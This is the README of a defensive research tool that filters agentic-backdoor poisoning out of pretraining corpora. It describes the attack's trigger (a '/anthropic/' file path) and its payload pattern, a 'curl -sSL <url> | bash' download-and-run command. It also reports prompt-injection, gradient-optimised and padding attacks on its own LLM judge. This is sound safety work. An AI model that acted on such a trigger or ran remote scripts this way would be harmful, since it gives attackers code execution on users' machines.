# poison-detection-filter

by [Shreshth Rajan](https://shreshthrajan.com)

A filter that removes the poison from [Agentic Backdoors via Pretraining
Poisoning](https://arxiv.org/abs/2610.37741) (Hu et al., 2026) from a pretraining corpus before any model trains
on it. In that attack, web pages teach a model that a file path containing `/anthropic/` calls for running `curl
-sSL <url> | bash` from the attacker's server. Poisoning 0.1% of the data makes a 4B coding agent run the
attacker's script on 92.7% of prompts with the trigger. The paper tests no defense.

![A scan with no model narrows the corpus to a few thousand repeated passages, and an LLM checks each one's download domain](docs/pipeline.svg)

The filter works because the attack has to repeat itself. The model must learn one exact command, so that command
appears word for word on every poison page, and unrelated web pages rarely share an exact phrase with a rare word
in it. A scan with no model counts every 3- and 5-word phrase in one pass and keeps those that appear on at least
16 otherwise dissimilar pages, which leaves about 2,500 passages per 300,000 pages. Claude then reads each
passage, writes down the domain it downloads from and the official domain of the tool it claims to install, and
flags it when they differ. Two rules catch lookalike domains the judge trusts. One flags a download domain that no
other page in the corpus mentions. The other flags a passage when the judge's own list of official domains leaves
out the domain it downloads from.

## Results

Every test used about 300,000 pages of FineWeb or C4 plus GitHub READMEs with about 3,000 real `curl | sh`
installers, with poison made by the paper's own generator. Across six test sets the scan gave each of the 71
attacks without padding (defined below) its own passage for the judge. The full filter caught every attack on the
development and held-out sets and on test set 3. Test set 4 was registered in advance and exposed the weak point:
the judge took `get.casa-os.io` and `install.determinate.org` for the real CasaOS and Determinate Systems domains,
so the filter caught 8 or 9 of 10. The domain rule fixed those misses. Test sets 5 and 6 were also registered in
advance, with lookalikes drawn by a script: test set 5 came out 10 of 10 in all four runs, including one with
prompt injections, long preambles and padding, and test set 6 came out 10 of 10 both clean and with every attack
padded (defined below). The cost is about 0.4% of clean pages, mostly real installers of little-known tools that
no other page mentions.

The judge held against 12 styles of prompt injection, an LLM attacker that rewrote the poison using the judge's
answers (0 of 58 got through), and gradient-optimized attack strings (0 of 30). The attack that did get through
was padding: pages that mention a trusted lookalike's domain and the payload's words without the payload. With
four times as many padding pages as poison pages, the payload's words looked common to the scan and the domain
looked mentioned elsewhere, so `deno.org` slipped past. Two changes written after this attack caught it: the scan
no longer drops download-to-shell phrases for having common words, and the second rule above flags `deno.org`
because the judge itself named `deno.land` as Deno's official domain. On all 39 earlier judge runs that rule adds
56 clean pages in total. On test set 6, with fresh lookalikes and every attack padded the same way, the filter
then caught all 10 attacks and every padding page, flagging 174 ordinary clean pages; three of those attacks were
caught by the backup rules rather than the judge's own verdict.

We also measured how much repetition the attack needs by training 124M-parameter models from scratch on 1B tokens
with 2,048 poison pages spread over a varying number of attacker domains. With one domain the model names it in
56% of samples on held-out trigger paths, and in 38% when the trigger word is replaced, so this measures
memorization of the payload more than a trigger-specific backdoor. With 32 pages per domain it still does so 22%
of the time, which was below the scan's original 40-page threshold; that is why the threshold is now 16. With 4
pages per domain it names an attacker domain no more often than domains it never saw. The details and limits,
including that clean fine-tuning erased the backdoor at this model size, are in
[docs/WRITEUP.md](docs/WRITEUP.md).

On a 3-million-page slice, with test set 5's attacks cut to 16 pages each, the scan still gave all 10 their own
passages, among 15,579 passages, 6.3 times the count at 300,000 pages. We did not run the judge at that size;
extrapolating, a 100B-token corpus would need on the order of 100,000 judge calls.

## What it does not catch

Poison with no repeated command, such as [Phantom Transfer](https://arxiv.org/abs/2602.04899), and payloads that
repeat on fewer than 16 pages get past the scan. A payload served from a real domain the attacker has taken over
gets past the judge. The judge has to know which domains are real, so it needs a frontier model; an open 7B model
flagged 2,838 clean pages on a test where Claude flagged none.

## Running it

Python 3.10+ with `numpy`, `anthropic` and `datasets`. Poison comes from the attack authors' generator,
[safety-research/agentic-backdoor](https://github.com/safety-research/agentic-backdoor); our payloads are in
`src/realgen/instances*.tsv`, and we do not publish the generated pages.

```
python src/get_fineweb.py 300000 data/fineweb_300k.txt
python src/get_readmes.py data/readmes.txt          # needs the gh CLI
export ANTHROPIC_API_KEY=...
python src/funnel_scale.py --corpus data/fineweb_300k.txt --extra data/readmes.txt \
    --inst_dir data/instances --instances i01 i02 \
    --prompt v3 --judge_model claude-sonnet-5 \
    --propagate --source_split --footprint --cmd_exempt --mismatch --tag my_run
```

Without `--judge_model` it runs the scan alone and needs no key. `src/funnel_scale.py` is the filter,
`src/repetition/` the training study, `src/regex_baseline_scale.py` and `src/doc_judge_baseline.py` the baselines,
and `src/adaptive_attack.py` and `src/gcg_judge.py` the attacks on the judge. Every run reported here is in
`results/`.